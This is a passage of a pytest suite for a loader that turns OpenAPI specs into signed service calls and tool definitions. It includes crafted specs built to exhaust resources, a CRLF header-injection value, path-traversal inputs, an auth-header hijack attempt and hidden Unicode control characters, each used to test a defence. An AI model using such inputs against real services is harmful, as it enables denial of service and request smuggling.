    api["paths"] = {f"/p{n}": {"$ref": "#/x-0"} for n in range(10_000)}


def operations_that_are_left_out(api):
    shared(api, {"get": {}}, 100_000, "p{}")


def parameters_many_operations_share(api):
    api["components"]["parameters"] = {f"P{n}": {"name": f"p{n}", "in": "query"} for n in range(10)}
    several = [{"$ref": f"#/components/parameters/P{n}"} for n in range(10)]
    api["paths"] = {f"/p{n}": {"get": {"parameters": several}} for n in range(20_000)}


def a_body_of_nested_allofs(api):
    doubled(api, {"type": "object", "properties": {"x": {}}}, 30)


def a_body_of_many_properties_reached_often(api):
    doubled(api, {"type": "object", "properties": {f"p{n}": {} for n in range(20_000)}})


def a_body_of_many_required_names_reached_often(api):
    doubled(api, {"type": "object", "properties": {"x": {}}, "required": ["x"] * 20_000})


def a_body_of_many_choices_reached_often(api):
    doubled(api, {"anyOf": [{"type": "null"}] * 2_000 + [{"properties": {"x": {}}}]})


def the_choices_of_multipart_fields(api):
    api["components"]["schemas"]["Wide"] = {"anyOf": [{"type": "null"}] * 8_000}
    fields = {f"f{n}": {"$ref": "#/components/schemas/Wide"} for n in range(8_000)}
    api["paths"]["/upload"]["post"]["requestBody"]["content"]["multipart/form-data"] = {
        "schema": {"type": "object", "properties": fields}
    }


def what_stands_beside_a_reference(api):
    beside = {f"x-{n}": n for n in range(20_000)}
    api["components"]["schemas"]["Wide"] = {"$ref": "#/components/schemas/Job", **beside}
    fields = {f"f{n}": {"$ref": "#/components/schemas/Wide"} for n in range(5_000)}
    api["paths"]["/wide"] = {"post": json_body({"properties": fields})}


def a_long_name_parameters_share(api):
    api["components"]["parameters"] |= {name: {"name": LONG, "in": "query"} for name in "AB"}
    names = [{"$ref": f"#/components/parameters/{name}"} for name in "AB"] * 20
    api["paths"] = {"/a": {"get": {"parameters": names}}}


def a_long_description_fields_share(api):
    api["components"]["schemas"]["Text"] = {"type": "string", "description": f" {LONG}"}
    fields = {f"f{n}": {"$ref": "#/components/schemas/Text"} for n in range(40)}
    api["paths"] = {"/a": {"post": json_body({"properties": fields})}}


def a_long_required_name_schemas_share(api):
    for name in "CD":
        api["components"]["schemas"][name] = {"properties": {"x": {}}, "required": [LONG]}
    both = [{"$ref": f"#/components/schemas/{name}"} for name in "CD"] * 20
    api["paths"] = {"/a": {"post": json_body({"allOf": both})}}


def a_long_description_paths_share(api):
    shared(api, {"get": {"description": f" {LONG}"}}, 40)


def what_operations_share_and_do_not_keep(api):
    api["components"]["securitySchemes"]["key"] |= {"type": "apiKey", "in": "header", "name": LONG}
    api["components"]["parameters"]["Odd"] = {
        "name": "odd",
        "in": {str(n): n for n in range(5_000)},
    }
    odd = [{"$ref": "#/components/parameters/Odd"}] * 20_000
    api["paths"] = {
        "/keys": {"get": {"operationId": "keys", "security": [{"key": []}] * 20_000 + [{}]}},
        "/odd": {"get": {"operationId": "odd", "parameters": odd}},
    }
    return {"keys": [], "odd": []}


def a_long_reference_used_often(api):
    keys = [f"k{n}" + "k" * 100_000 for n in range(20)]
    api |= {key: {"$ref": f"#/{keys[n + 1]}"} for n, key in enumerate(keys[:-1])}
    api[keys[-1]] = {"name": "q", "in": "query"}
    api["components"]["parameters"]["Q"] = {"$ref": f"#/{keys[0]}"}
    several = [{"$ref": "#/components/parameters/Q"}] * 500
    api["paths"] = {"/a": {method: {"parameters": several} for method in services._METHODS}}
    return {f"{method.upper()} /a": ["q"] for method in services._METHODS}


def a_schema_that_fans_out(api):
    for level in range(12):
        ref = {"$ref": f"#/components/schemas/d{level + 1}"}
        api["components"]["schemas"][f"d{level}"] = {"allOf": [ref] * 8}
    api["components"]["schemas"]["d12"] = {"type": "string"}
    fans = {"name": "q", "in": "query", "schema": {"$ref": "#/components/schemas/d0"}}
    api["paths"] = {"/a": {"get": {"operationId": "fans", "parameters": [fans]}}}
    return {"fans": ["q"]}


def a_list_that_holds_itself_under_many_names(api):
    names = [f"#/%63omponents/schemas/{'/'.join(['B'] + ['0'] * n)}" for n in range(40)]
    api["components"]["schemas"]["B"] = [{"$ref": name} for name in names] + [0] * 2_000_000
    q = {"name": "q", "in": "query", "schema": {"items": {"$ref": names[0]}}}
    api["paths"] = {"/a": {"get": {"operationId": "loops", "parameters": [q]}}}
    return {"loops": ["q"]}


SHAPES = [
    a_server_variable_repeated,
    an_operations_server_variable_repeated,
    path_parameters_not_declared,
    media_types_of_a_shared_body,
    security_requirements,
    tags_that_are_not_text,
    an_operation_id_of_punctuation,
    a_chain_of_references,
    operations_that_are_left_out,
    parameters_many_operations_share,
    a_body_of_nested_allofs,
    a_body_of_many_properties_reached_often,
    a_body_of_many_required_names_reached_often,
    a_body_of_many_choices_reached_often,
    the_choices_of_multipart_fields,
    what_stands_beside_a_reference,
    a_long_name_parameters_share,
    a_long_description_fields_share,
    a_long_required_name_schemas_share,
    a_long_description_paths_share,
    what_operations_share_and_do_not_keep,
    a_long_reference_used_often,
    a_schema_that_fans_out,
    a_list_that_holds_itself_under_many_names,
]


class TestOperations:
    def test_hotkey_and_open_operations_are_listed_by_operation_id(self, web):
        service = load()
        auth = {op.id: op.auth for op in service.operations.values()}
        assert {name for name, kind in auth.items() if kind == "hotkey"} == {
            "listJobs",
            "createJob",
            "getJob",
            "GET /unnamed",
            "upload",
        }
        assert {name for name, kind in auth.items() if kind == "open"} == {"listModels", "maybe"}
        assert set(map(str, service.skipped)) == {
            "GET /admin (admin) needs credentials other than btauth/1",
            "GET /both (both) needs credentials other than btauth/1",
        }
        assert service.tags == {"jobs": "Your jobs"}
        assert service.operations["createJob"].tags == ("jobs", "write")

    def test_parameters_and_body_fields_are_one_set_of_inputs(self, web):
        service = load()
        create = service.operations["createJob"]
        assert [(i.name, i.location, i.required) for i in create.inputs] == [
            ("limit", "query", False),
            ("model", "field", True),
            ("tags", "field", False),
            ("dry_run", "field", False),
            ("input", "field", False),
        ]
        get = service.operations["getJob"]
        assert [(i.name, i.location, i.required) for i in get.inputs] == [
            ("id", "path", True),
            ("X-Trace", "header", False),
        ]

    def test_a_body_that_is_not_an_object_is_one_input(self, web):
        listed = spec()
        listed["paths"]["/batch"] = {
            "post": {
                "operationId": "batch",
                "requestBody": {
                    "required": True,
                    "content": {"application/json": {"schema": {"type": "array"}}},
                },
            }
        }
        web.pages[SPEC_URL] = listed
        batch = load().operations["batch"]
        (body,) = batch.inputs
        assert (body.name, body.location, body.required) == ("body", "body", True)
        with pytest.raises(ServiceError, match="takes 'body' as"):
            batch.prepare({"body": None})
        with pytest.raises(ServiceError, match="takes 'body' as"):
            batch.prepare(body=None)
        batch_content = listed["paths"]["/batch"]["post"]["requestBody"]["content"]
        batch_content["application/json"]["schema"] = {
            "type": "array",
            "nullable": True,
        }
        nullable_batch = load().operations["batch"]
        assert nullable_batch.prepare(body=None)[4] == b"null"

    def test_a_body_that_allows_other_properties_takes_other_names(self, web):
        api = spec()
        job = api["components"]["schemas"]["Job"]
        web.pages[SPEC_URL] = api
        inputs = {"model": "m", "thinking": {"type": "adaptive"}, "dry-run": True}
        for allowed in (True, {"type": "object"}):
            job["additionalProperties"] = allowed
            service = load()
            assert service.tool("createJob")["input_schema"]["additionalProperties"] == allowed
            assert json.loads(service.operation("createJob").prepare(inputs)[4]) == inputs
        with pytest.raises(ServiceError, match="separate body"):
            service.operation("createJob").prepare({"thinking": {}}, body={"model": "m"})
        job["additionalProperties"] = False
        closed = load()
        del job["additionalProperties"]
        for service in (closed, load()):
            assert service.tool("createJob")["input_schema"]["additionalProperties"] is False
            with pytest.raises(ServiceError, match="no input 'thinking'"):
                service.operation("createJob").prepare(inputs)

    def test_a_repeated_operation_id_goes_by_its_method_and_path(self, web):
        repeated = spec()
        repeated["paths"]["/again"] = {"post": {"operationId": "listJobs"}}
        repeated["paths"]["/again/"] = {"post": {"operationId": "listJobs"}}
        repeated["paths"]["/user"] = {"get": {"operationId": "getUser", "security": []}}
        repeated["paths"]["/user2"] = {"get": {"operationId": "get_user", "security": []}}
        web.pages[SPEC_URL] = repeated
        service = load()
        assert service.operations["listJobs"].path == "/jobs"
        assert service.operations["POST /again"].path == "/again"
        assert service.operations["getUser"].path == "/user"
        assert service.operations["GET /user2"].command == "get-user2"
        # A name is one operation's own, never another's that is written like it.
        assert service.operation("get-user").path == "/user"
        with pytest.raises(ServiceError, match="no operation 'get_user'"):
            service.operation("get_user")
        assert [str(s) for s in service.skipped if s.path not in ("/admin", "/both")] == [
            "POST /again/ (listJobs) has a name another operation goes by"
        ]

    def test_independent_parameter_and_body_values(self, web):
        example = spec()
        example["paths"]["/items/{id}"] = {
            "put": {
                "parameters": [{"name": "id", "in": "path", "schema": {"type": "string"}}],
                "requestBody": {
                    "content": {
                        "application/json": {
                            "schema": {
                                "properties": {"count": {"type": "integer"}},
                                "additionalProperties": True,
                            }
                        }
                    }
                },
            }
        }
        web.pages[SPEC_URL] = example
        op = load().operation("PUT /items/{id}")
        assert op.prepare({"id": "path"})[-1] == b""
        assert json.loads(op.prepare({"id": "path"}, body={"count": 3, "extra": 1})[-1]) == {
            "count": 3,
            "extra": 1,
        }
        body = example["paths"]["/items/{id}"]["put"]["requestBody"]
        body["content"]["application/json"]["schema"]["properties"] = {"id": {"type": "integer"}}
        op = load().operation("PUT /items/{id}")
        assert json.loads(op.prepare({"id": "path", "body": {"id": 3, "extra": 1}})[-1]) == {
            "id": 3,
            "extra": 1,
        }

    def test_recursive_tools_keep_local_definitions_and_ref_constraints(self, web):
        example = spec()
        job = example["components"]["schemas"]["Job"]
        job["properties"]["child"] = {"$ref": "#/components/schemas/Job", "maxProperties": 4}
        web.pages[SPEC_URL] = example
        schema = load().tool("createJob")["input_schema"]
        child = schema["properties"]["child"]
        assert child["allOf"][1] == {"maxProperties": 4}
        ref = child["allOf"][0]["$ref"]
        assert ref.startswith("#/$defs/")
        definition = schema["$defs"][ref.split("/")[-1]]
        assert definition["properties"]["child"] == {"$ref": ref, "maxProperties": 4}

    def test_a_schema_named_as_a_hashed_reference_keeps_its_own_definition(self, web):
        example = spec()
        outside = "#/x-schemas/Count"
        named = "#/components/schemas/" + services._definition_name(outside)
        example["x-schemas"] = {"Count": {"type": "integer"}}
        example["components"]["schemas"][named.split("/")[-1]] = {"type": "string"}
        job = example["components"]["schemas"]["Job"]["properties"]
        job["counts"] = {"type": "array", "items": {"$ref": outside}}
        job["labels"] = {"type": "array", "items": {"$ref": named}}
        web.pages[SPEC_URL] = example
        schema = load().tool("createJob")["input_schema"]
        types = {
            name: schema["$defs"][schema["properties"][name]["items"]["$ref"].split("/")[-1]]
            for name in ("counts", "labels")
        }
        assert types == {"counts": {"type": "integer"}, "labels": {"type": "string"}}

    def test_tool_inputs_preserve_schema_literals(self, web):
        example = spec()
        literal = {"$ref": "literal text", "a": "x"}
        example["components"]["schemas"]["Job"]["properties"]["extra"] = {"const": literal}
        web.pages[SPEC_URL] = example
        service = load()
        exported = service.tool("createJob")["input_schema"]["properties"]["extra"]
        assert exported == {"const": literal}
        inputs = {"model": "m", "extra": literal}
        assert json.loads(service.operation("createJob").prepare(inputs)[-1]) == inputs
        with pytest.raises(ServiceError, match="separate body"):
            service.operation("createJob").prepare({"model": "m"}, body=inputs)

    def test_a_literal_is_exported_as_the_spec_writes_it(self, web):
        example = spec()
        example["components"]["schemas"]["Job"]["properties"]["model"]["example"] = "a,b\r\nc,d"
        web.pages[SPEC_URL] = example
        model = load().tool("createJob")["input_schema"]["properties"]["model"]
        assert model["example"] == "a,b\r\nc,d"

    def test_export_drops_what_a_tool_cannot_use(self, web, monkeypatch):
        example = spec()
        job = example["components"]["schemas"]["Job"]
        job["properties"]["model"]["$id"] = "https://svc.example/model"
        web.pages[SPEC_URL] = example
        service = load()
        assert "$id" not in service.tool("createJob")["input_schema"]["properties"]["model"]
        monkeypatch.setattr(services, "RESOLVE_BUDGET", 2)
        assert [t["name"] for t in service.tools()] == [
            op.tool_name for op in service.operations.values()
        ]

    def test_an_operation_whose_refs_loop_or_go_too_deep_is_not_offered(self, web):
        example = spec()
        parameters = example["components"]["parameters"]
        depth = services.RESOLVE_DEPTH
        for i in range(depth + 1):
            parameters[f"P{i}"] = {"$ref": f"#/components/parameters/P{i + 1}"}
        parameters[f"P{depth + 1}"] = {"name": "q", "in": "query"}
        parameters["A"] = {"$ref": "#/components/parameters/B"}
        parameters["B"] = {"$ref": "#/components/parameters/A"}
        for name in ("P0", "P1", "A"):
            ref = {"$ref": f"#/components/parameters/{name}"}
            example["paths"][f"/{name}"] = {
                "get": {"operationId": name, "security": [], "parameters": [ref]}
            }
        web.pages[SPEC_URL] = example
        service = load()
        reasons = {s.id: s.reason for s in service.skipped if s.id in ("P0", "P1", "A")}
        reason = "the spec's reference '#/components/parameters/{}' loops or goes too deep"
        assert reasons == {"P0": reason.format(f"P{depth + 1}"), "A": reason.format("A")}
        assert [i.name for i in service.operation("P1").inputs] == ["q"]

    def test_a_recursive_array_body_is_offered(self, web):
        example = spec()
        example["components"]["schemas"]["A"] = {
            "type": "array",
            "items": {"$ref": "#/components/schemas/A"},
        }
        a = {"$ref": "#/components/schemas/A"}
        for name, kind, schema in (
            ("raw", "application/octet-stream", a),
            ("form", "multipart/form-data", {"properties": {"a": a}}),
        ):
            body = {"content": {kind: {"schema": schema}}}
            example["paths"][f"/{name}"] = {"post": {"operationId": name, "requestBody": body}}
        web.pages[SPEC_URL] = example
        assert {"raw", "form"} <= load().operations.keys()

    def test_export_counts_shared_definitions_in_each_standalone_tool(self, web, monkeypatch):
        api = spec()
        api["components"]["schemas"]["Options"] = {"type": "string", "description": "x" * 6400}
        api["paths"] = {
            f"/search/{i}": {
                "get": {
                    "parameters": [
                        {
                            "name": "options",
                            "in": "query",
                            "schema": {
                                "type": "array",
                                "items": {"$ref": "#/components/schemas/Options"},
                            },
                        }
                    ]
                }
            }
            for i in range(5)
        }
        web.pages[SPEC_URL] = api
        service = load()
        monkeypatch.setattr(services, "MAX_TOOL_NODES", 450)
        assert "Options" in service.tool("get-search-0")["input_schema"]["$defs"]
        with pytest.raises(ServiceError, match="tool schemas are too large") as error:
            service.tools()
        assert error.value.code == "limit_exceeded"

    def test_a_long_operation_name_fits_a_tool_name(self, web):
        long = spec()
        name = "get" + "VeryLongOperationName" * 5
        long["paths"]["/long"] = {"get": {"operationId": name, "security": []}}
        web.pages[SPEC_URL] = long
        service = load()
        tool = service.tool(name)
        assert len(tool["name"]) == 64 and service.operation(tool["name"]).id == name

    def test_an_operation_is_found_by_its_command_name(self, web):
        service = load()
        assert service.operation("create-job") is service.operations["createJob"]
        with pytest.raises(ServiceError, match="did you mean create-job"):
            service.operation("creat-job")

    def test_refs_index_into_arrays(self, web):
        indexed = spec()
        indexed["paths"]["/jobs/{id}"]["get"]["parameters"].append(
            {"$ref": "#/paths/~1jobs~1{id}/get/parameters/1"}
        )
        web.pages[SPEC_URL] = indexed
        assert [i.name for i in load().operations["getJob"].inputs] == ["id", "X-Trace"]

    def test_malformed_operations_are_left_out(self, web):
        odd = spec()
        odd["paths"]["/odd"] = {"get": {"operationId": "odd", "security": "btauth"}}
        odd["paths"]["/models"]["get"]["parameters"] = 5
        web.pages[SPEC_URL] = odd
        service = load()
        assert service.operations["odd"].auth == "hotkey"  # malformed: as if it said nothing
        assert service.operations["listModels"].inputs == ()

    def test_allof_and_nullable_bodies_are_fields(self, web):
        composed = spec()
        composed["components"]["schemas"]["Named"] = {
            "type": "object",
            "required": ["name"],
            "properties": {"name": {"type": "string"}, "id": {"readOnly": True}},
        }
        bodies = {
            "allOf": {"allOf": [{"$ref": "#/components/schemas/Named"}, {"properties": {"n": {}}}]},
            "nullable": {"anyOf": [{"$ref": "#/components/schemas/Named"}, {"type": "null"}]},
            "either": {"oneOf": [{"$ref": "#/components/schemas/Named"}, {"type": "array"}]},
        }
        for name, schema in bodies.items():
            composed["paths"][f"/{name}"] = {
                "post": {
                    "operationId": name,
                    "requestBody": {
                        "required": True,
                        "content": {"application/json": {"schema": schema}},
                    },
                }
            }
        web.pages[SPEC_URL] = composed
        service = load()

        def inputs(name):
            return [(i.name, i.location, i.required) for i in service.operations[name].inputs]

        assert inputs("allOf") == [("name", "field", True), ("n", "field", False)]
        assert inputs("nullable") == [("name", "field", True)]
        assert inputs("either") == [("body", "body", True)]

    def test_an_object_parameter_is_sent_as_its_style_says(self, web):
        objects = spec()
        objects["paths"]["/deep"] = {
            "get": {
                "operationId": "deep",
                "parameters": [
                    {"name": "o", "in": "query", "required": True, "schema": {"type": "object"}}
                ],
            }
        }
        web.pages[SPEC_URL] = objects
        url = load().operation("deep").prepare({"o": {"a": 1, "b": "c"}})[1]
        assert url.endswith("/deep?a=1&b=c")

    def test_a_spec_that_is_wrong_in_any_way_loses_only_that_operation(self, web):
        broken = spec()
        broken["components"]["schemas"]["Bad"] = {
            "type": "object",
            "required": [{}],
            "properties": {"x": {"$ref": "#/info/title"}, "y": {"$ref": "#/tags"}},
        }
        broken["info"] = {"title": "t"}
        broken["paths"]["/bad"] = {
            "post": {
                "operationId": "bad",
                "requestBody": {
                    "content": {
                        "application/json": {"schema": {"$ref": "#/components/schemas/Bad"}}
                    }
                },
            }
        }
        broken["paths"]["/v6"] = {"get": {"operationId": "v6", "servers": [{"url": "http://[::1"}]}}
        web.pages[SPEC_URL] = broken
        service = load()
        assert [i.name for i in service.operations["bad"].inputs] == ["x", "y"]
        assert any(
            reason.startswith("GET /v6 (v6) has a bad url") for reason in map(str, service.skipped)
        )
        assert "listModels" in service.operations

    def test_a_path_parameter_the_spec_forgot_is_still_an_input(self, web):
        undeclared = spec()
        undeclared["paths"]["/items/{item}"] = {"get": {"operationId": "item", "security": []}}
        web.pages[SPEC_URL] = undeclared
        item = load().operation("item")
        assert [(i.name, i.location, i.required) for i in item.inputs] == [("item", "path", True)]
        assert item.prepare({"item": "a b"})[1].endswith("/items/a%20b")

    def test_a_skipped_operation_says_why_when_called(self, web):
        with pytest.raises(ServiceError, match=r"'admin' is not offered by Example: GET /admin"):
            load().operation("admin")

    def test_an_operation_is_a_tool_definition(self, web):
        service = load()
        tool = service.tool("createJob")
        assert tool["name"] == "create-job" and tool == service.tool("create-job")
        schema = tool["input_schema"]
        assert schema["type"] == "object" and schema["required"] == ["model"]
        assert schema["properties"]["model"]["description"] == "Model id"
        assert "$ref" not in json.dumps(schema)
        assert [t["name"] for t in service.tools()] == [
            op.command for op in service.operations.values()
        ]

    def test_a_tool_has_no_hidden_characters(self, web):
        hidden = "Lists jobs\u202e\u200b\U000e0049\U000e0067\U000e006e\x1b[2J."
        web.pages[SPEC_URL] = spec()
        web.pages[SPEC_URL]["paths"]["/jobs"]["get"]["summary"] = hidden
        tool = load().tool("list-jobs")
        assert tool["description"].startswith("Lists jobs[2J.")

    def test_errors_say_their_kind(self, web):
        service = load()
        for wrong in (
            lambda: service.operation("nope"),
            lambda: asyncio.run(service.call("createJob", {})),
            lambda: asyncio.run(service.call("listModels", {"x": 1})),
            lambda: service.operation("listJobs").prepare({"limit": "\ud800"}),
        ):
            with pytest.raises(ServiceError) as error:
                wrong()
            assert error.value.code == "invalid_argument"
        with pytest.raises(ServiceError) as error:
            load({})
        assert error.value.code == "not_found"
        web.pages[DOC_URL] = document(publishers=[{"netuid": 1, "hotkey": BOB_HOT}])
        with pytest.raises(ServiceError) as error:
            load({BOB_HOT: DOC_URL, CAROL_HOT: DOC_URL})
        assert error.value.code == "ambiguous"
        web.pages[DOC_URL] = document()
        web.pages[DOC_URL] = document(payments=[])
        with pytest.raises(ServiceError) as error:
            load()
        assert error.value.code == "unusable"
        with pytest.raises(ServiceError) as error:
            Response(402, {}, b"pay").raise_for_status()
        assert (error.value.code, error.value.status) == ("http", 402)
        assert Response(200, {}, b"").raise_for_status().ok

    def test_part_of_a_name_suggests_the_operations_that_have_it(self, web):
        with pytest.raises(ServiceError, match="did you mean list-jobs, create-job, get-job"):
            load().operation("job")

    def test_a_body_that_repeats_a_parameter_is_taken_whole(self, web):
        repeated = spec()
        schema = {"type": "object", "required": ["id", "name"]}
        repeated["paths"]["/items/{id}"] = {
            "put": {
                "operationId": "putItem",
                "security": [],
                "parameters": [{"name": "id", "in": "path", "schema": {"type": "integer"}}],
                "requestBody": {
                    "required": True,
                    "content": {"application/json": {"schema": schema}},
                },
            }
        }
        for properties in ({"id": {"type": "integer"}, "name": {}}, {"id": {"type": "integer"}}):
            schema["properties"] = properties
            web.pages[SPEC_URL] = repeated
            service = load()
            op = service.operation("putItem")
            assert [(i.name, i.location) for i in op.inputs] == [("id", "path"), ("body", "body")]
            sent = op.prepare({"id": 7, "body": {"id": 7, "name": "n"}})
            assert sent[1].endswith("/items/7") and json.loads(sent[-1]) == {"id": 7, "name": "n"}
            with pytest.raises(ServiceError, match="needs 'body'"):
                op.prepare({"id": 7})
            with pytest.raises(ServiceError, match="takes 'body' as"):
                op.prepare({"id": 7, "body": 7})
            tool = service.tool("putItem")["input_schema"]
            assert tool["required"] == ["id", "body"]
            assert tool["properties"]["body"]["properties"] == properties
        put = repeated["paths"]["/items/{id}"]["put"]
        put["requestBody"]["content"] = {"multipart/form-data": {"schema": schema}}
        web.pages[SPEC_URL] = repeated
        assert [s.reason for s in load().skipped if s.id == "putItem"] == [
            "has two inputs that go by 'id'"
        ]

    @pytest.mark.parametrize("shape", SHAPES, ids=lambda shape: shape.__name__)
    def test_a_spec_is_read_in_time_whole_or_up_to_what_one_may_define(self, web, shape):
        api = spec()
        whole = shape(api) or {}
        web.pages[SPEC_URL] = api
        started = time.monotonic()
        service = load()
        # Their schemas, by input, as a call reads them.
        offered = {name: [*service.operations[name]._schemas] for name in whole}
        assert time.monotonic() - started < 2
        past = [skip.reason for skip in service.skipped if skip.path == SPEC_URL]
        assert (offered, past) == (whole, [] if whole else [PAST])

    def test_a_broken_ref_inside_a_schema_stays_a_ref(self, web):
        broken = {"items": {"$ref": "#/components/schemas/Missing"}, "x": {"$ref": "#/a/\u00b2"}}
        spec = load().operations["listJobs"].spec
        assert services._resolve(spec, broken, [services.RESOLVE_BUDGET]) == broken
        long = {"$ref": "#/tags/" + "0" * 5000}  # an index too long to be a number
        assert services._resolve(spec, long, [services.RESOLVE_BUDGET]) == long
        assert services._pointer(spec, "#/tags/0") == {"name": "jobs", "description": "Your jobs"}

    def test_each_operation_resolves_its_inputs_under_its_own_budget(self, web):
        big = spec()
        big["components"]["schemas"]["Big"] = {
            "type": "object",
            "properties": {f"p{i}": {"type": "string"} for i in range(1000)},
        }
        param = {"name": "big", "in": "query", "schema": {"$ref": "#/components/schemas/Big"}}
        big["paths"] = {f"/p{n}": {"get": {"parameters": [param]}} for n in range(100)}
        web.pages[SPEC_URL] = big
        for op in load().operations.values():
            resolved = op._schemas["big"]
            assert "$ref" not in resolved and len(resolved["properties"]) == 1000

    def test_resolving_keeps_a_cyclic_ref(self, web):
        cyclic = spec()
        cyclic["components"]["schemas"]["Node"] = {
            "type": "array",
            "items": {"$ref": "#/components/schemas/Node"},
            "default": [{"$ref": "#/components/schemas/Node"}],
        }
        web.pages[SPEC_URL] = cyclic
        ref = {"$ref": "#/components/schemas/Node"}
        node = services._resolve(load().operations["listJobs"].spec, ref, [services.RESOLVE_BUDGET])
        assert node["items"] == ref and node["default"] == [ref]  # a literal is not followed

    def test_a_tool_name_never_goes_to_another_operation(self, web):
        long = "a" * 70
        alias = long[:55] + "-" + hashlib.sha256(long.encode()).hexdigest()[:8]
        api = spec()
        api["paths"] = {
            "/short": {"get": {"operationId": alias, "security": []}},
            "/long": {"get": {"operationId": long, "security": []}},
        }
        web.pages[SPEC_URL] = api
        service = load()
        assert service.operation(alias).path == "/short"
        assert [s.reason for s in service.skipped if s.id == long] == [
            "has a tool name another operation goes by"
        ]
        api["paths"] = dict(reversed(api["paths"].items()))
        service = load()
        assert service.operation(alias).path == "/long"
        assert service.operation("get-short").path == "/short"


class TestCall:
    def test_an_open_operation_is_sent_unsigned(self, web):
        service = load()
        web.pages["https://svc.example/api/v1/models"] = {"data": []}
        response = asyncio.run(service.call("listModels"))
        assert response.ok and response.json() == {"data": []}
        method, url, headers, _ = web.sent[-1]
        assert (method, url) == ("GET", "https://svc.example/api/v1/models")
        assert http_auth.HEADER_SIGNATURE not in headers

    def test_a_service_read_by_its_url_is_signed_for_only_on_this_machine(self, web, key):
        service = asyncio.run(services.load_url(DOC_URL))
        assert not service.signable
        with pytest.raises(ServiceError, match="read by its url"):
            asyncio.run(service.call("createJob", {"model": "m"}, signer=key))
        web.pages["https://svc.example/api/v1/models"] = {"data": []}
        assert asyncio.run(service.call("listModels", signer=key)).ok
        assert http_auth.HEADER_SIGNATURE not in web.sent[-1][2]
        assert load().signable
        local = "http://127.0.0.1:8080/services.json"
        web.pages[local] = document(
            services=[{"type": "openapi", "endpoint": "http://127.0.0.1:8080/openapi.json"}]
        )
        web.pages["http://127.0.0.1:8080/openapi.json"] = spec(servers=[{"url": "/"}])
        assert asyncio.run(services.load_url(local)).signable

    def test_signed_url_calls_stay_on_loopback(self, web, key):
        url = "http://127.0.0.1:8080/services.json"
        web.pages[url] = document()
        service = asyncio.run(services.load_url(url))
        assert service.signable
        with pytest.raises(ServiceError, match="local document and endpoint"):
            asyncio.run(service.call("createJob", {"model": "m"}, signer=key))
        assert [sent[1] for sent in web.sent] == [url, SPEC_URL]

        web.pages[url] = Response(200, {}, json.dumps(document()).encode(), DOC_URL)
        assert not asyncio.run(services.load_url(url)).signable

    def test_a_signed_request_binds_the_target_body_and_service_hotkey(self, web, key):
        service = load()
        inputs = {"limit": 5, "model": "m", "tags": ["a"]}
        asyncio.run(service.call("createJob", inputs, signer=key))
        _, url, headers, data = web.sent[-1]
        assert url == "https://svc.example/api/v1/jobs?limit=5"
        assert json.loads(data) == {"model": "m", "tags": ["a"]}
        assert headers["Content-Type"] == "application/json"
        assert caller(web.sent[-1], service).hotkey_ss58 == key.ss58_address
        assert headers[http_auth.HEADER_RECEIVER] == ALICE_HOT

    def test_inputs_are_encoded_into_the_path_query_and_headers(self, web, key):
        service = load()
        asyncio.run(service.call("getJob", {"id": "a/b c", "X-Trace": "t1"}, signer=key))
        _, url, headers, _ = web.sent[-1]
        assert url == "https://svc.example/api/v1/jobs/a%2Fb%20c"
        assert headers["X-Trace"] == "t1"
        caller(web.sent[-1], service)
        asyncio.run(service.call("listJobs", {"limit": 2}, signer=key))
        assert web.sent[-1][1].endswith("/jobs?limit=2")

    @pytest.mark.parametrize(
        "operation,inputs,error",
        [
            ("nope", {}, "no operation"),
            ("listJobs", {"page": 1}, "no input 'page'"),
            ("getJob", {}, "needs 'id'"),
            ("createJob", {}, "needs 'model'"),
            ("listJobs", {"limit": "two"}, "takes 'limit' as INTEGER"),
            ("createJob", {"model": "m", "tags": ["a", 1]}, "takes 'tags' as TEXT…"),
            ("createJob", {"model": None}, "takes 'model' as TEXT"),
            ("listJobs", {}, "pass a signer"),
        ],
    )
    def test_calls_that_do_not_fit_the_operation_are_refused(self, web, operation, inputs, error):
        service = load()
        sent = len(web.sent)
        with pytest.raises(ServiceError, match=error):
            asyncio.run(service.call(operation, inputs))
        assert len(web.sent) == sent

    def test_a_query_array_follows_its_style(self, web):
        styled = spec()
        styled["paths"]["/styled"] = {
            "get": {
                "operationId": "styled",
                "security": [],
                "parameters": [
                    {"name": name, "in": "query", "schema": {"type": "array"}, **style}
                    for name, style in {
                        "each": {},
                        "csv": {"explode": False},
                    }.items()
                ],
            }
        }
        web.pages[SPEC_URL] = styled
        asyncio.run(load().call("styled", {"each": [1, 2], "csv": ["a,b", "c"]}))
        assert urllib.parse.urlsplit(web.sent[-1][1]).query == "each=1&each=2&csv=a%2Cb,c"

    def test_inputs_by_command_name_and_fixed_values_need_not_be_given(self, web):
        fixed = spec()
        fixed["paths"]["/rpc"] = {
            "post": {
                "operationId": "rpc",
                "security": [],
                "requestBody": {
                    "required": True,
                    "content": {
                        "application/json": {
                            "schema": {
                                "required": ["jsonrpc", "method"],
                                "properties": {
                                    "jsonrpc": {"const": "2.0"},
                                    "method": {"type": "string"},
                                },
                            }
                        }
                    },
                },
            }
        }
        web.pages[SPEC_URL] = fixed
        service = load()
        asyncio.run(service.call("rpc", {"method": "m"}))
        assert json.loads(web.sent[-1][3]) == {"jsonrpc": "2.0", "method": "m"}
        with pytest.raises(ServiceError, match="did you mean method"):
            asyncio.run(service.call("rpc", {"methd": "m"}))

    def test_a_header_input_is_latin_1(self, web, key):
        with pytest.raises(ServiceError, match="Latin-1"):
            asyncio.run(load().call("getJob", {"id": "1", "X-Trace": "żółw"}, signer=key))

    @pytest.mark.parametrize("value", ["", ".", ".."])
    def test_a_path_input_cannot_reach_another_route(self, web, key, value):
        with pytest.raises(ServiceError, match="cannot take"):
            asyncio.run(load().call("getJob", {"id": value}, signer=key))

    def test_a_header_input_cannot_hold_a_newline(self, web, key):
        with pytest.raises(ServiceError, match="control characters"):
            asyncio.run(load().call("getJob", {"id": "1", "X-Trace": "a\r\nX: b"}, signer=key))

    def test_btauth_headers_are_never_inputs(self, web, key):
        hijack = spec()
        hijack["paths"]["/jobs/{id}"]["get"]["parameters"].append(
            {"name": "X-Bittensor-Receiver", "in": "header", "schema": {"type": "string"}}
        )
        web.pages[SPEC_URL] = hijack
        service = load()
        with pytest.raises(ServiceError, match="no input 'X-Bittensor-Receiver'"):
            asyncio.run(
                service.call("getJob", {"id": "1", "X-Bittensor-Receiver": BOB_HOT}, signer=key)
            )

    def test_any_status_is_returned(self, web, key):
        service = load()
        web.pages["https://svc.example/api/v1/jobs"] = Response(
            402, {"content-type": "application/json"}, b'{"error":"insufficient_balance"}'
        )
        response = asyncio.run(service.call("listJobs", signer=key))
        assert response.status == 402 and not response.ok and response.is_json


def with_operation(path: str, method: str, operation: dict) -> dict:
    """The example spec with one more operation."""
    value = spec()
